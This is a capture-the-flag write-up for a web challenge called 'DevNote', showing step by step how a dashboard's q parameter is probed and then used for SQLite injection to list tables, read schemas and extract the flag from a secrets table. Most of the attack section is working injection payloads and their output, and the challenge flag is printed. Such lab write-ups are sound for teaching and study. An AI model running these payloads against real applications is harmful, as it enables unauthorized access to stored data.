---
id: "EX-CB6910"
title: "DevNote"
date: "2026-10-11"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: web
field: web
summary: "A dashboard input reached a SQL query and exposed a boundary between search data and query logic."
tags: ["sqli","sqlite","web"]
status: ended
draft: false
challengeNumber: 2
---


# DevNote — Web

**Description:** Are you privileged enough to get the flag

**Vulnerability:** SQL Injection / Broken Access Control

## 1. Reconnaissance

Opened the challenge website and inspected the login page source. Found guest credentials exposed in an HTML comment:

```
<!--guest:guest123 -->
```

Logged in using these credentials and reached `/dashboard`.

The dashboard mentioned that only admins should access sensitive data, but also exposed an internal developer query interface:

```
/dashboard?q=
```

This looked like a potential injection point since the `q` parameter accepts user-controlled input.

![Pasted image 20261011085927](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011085927.png)

![Pasted image 20261011085947](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011085947.png)

## 2. Testing the Query Parameter

Started by supplying a simple value:

```
/dashboard?q=hello
```

Response:

```
no such column: hello
```

This suggested that the input was being interpreted as SQL rather than ordinary text.

Also tested `{{7*7}}` for SSTI, which returned `unrecognized token: "{"`. A single quote (`%27`) also produced an SQL syntax error.

To verify SQL execution, tested:

```
/dashboard?q=1
```

Response:

```
[{'1': 1}]
```

Then queried the SQLite version:

```
sqlite_version()
```

Response:

```
[{'sqlite_version()': '3.46.1'}]
```

This confirmed that the parameter could execute SQLite expressions.

![Pasted image 20261011090013](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090013.png)
![Pasted image 20261011090022](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090022.png)
![Pasted image 20261011090041](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090041.png)
![Pasted image 20261011090053](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090053.png)


![Pasted image 20261011090103](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090103.png)

## 3. Database Enumeration

Since SQL expressions were being executed, I tried enumerating the database tables using SQLite's `sqlite_master` table.

```
(SELECT group_concat(name) FROM sqlite_master WHERE type='table')
```

Result:

```
users,secrets
```

The `secrets` table looked relevant to the challenge.

Next, retrieved the table definitions to identify their columns:

```
(SELECT group_concat(sql, ' | ') FROM sqlite_master WHERE type='table')
```

The response revealed:

```
CREATE TABLE users (
    id INTEGER PRIMARY KEY,
    username TEXT,
    password TEXT
);

CREATE TABLE secrets (
    id INTEGER PRIMARY KEY,
    data TEXT
);
```

Now we knew that the `secrets` table contained a `data` column.

![Pasted image 20261011090123](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090123.png)

![Pasted image 20261011090137](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011090137.png)

## 4. Flag Extraction

Used a scalar subquery to retrieve the contents of `secrets.data`:

```
(SELECT group_concat(data, ' | ') FROM secrets)
```

Submitted through:

```
/dashboard?q=(SELECT group_concat(data, ' | ') FROM secrets)
```

The query successfully returned the flag, even though the session was authenticated only as `guest`.

![Pasted image 20261011085751](/experiments/vault-kpmg-web-2-devnote/Pasted%20image%2020261011085751.png)


## Flag

```
KPMG_CTF{gTmzU26B2Q7Mguxtcwi8YfBbHxIsD8m_B-rhNjTwBT4}
```

## Conclusion

The developer query interface directly executed user-controlled SQL expressions. Since guest users could access this interface without proper authorization restrictions, it was possible to enumerate the database and retrieve sensitive information.

The flag was extracted directly from the `secrets` table without requiring admin credentials.


/dashboard?q=(SELECT group_concat(data, ' | ') FROM secrets)


`KPMG_CTF{gTmzU26B2Q7Mguxtcwi8YfBbHxIsD8m_B-rhNjTwBT4}`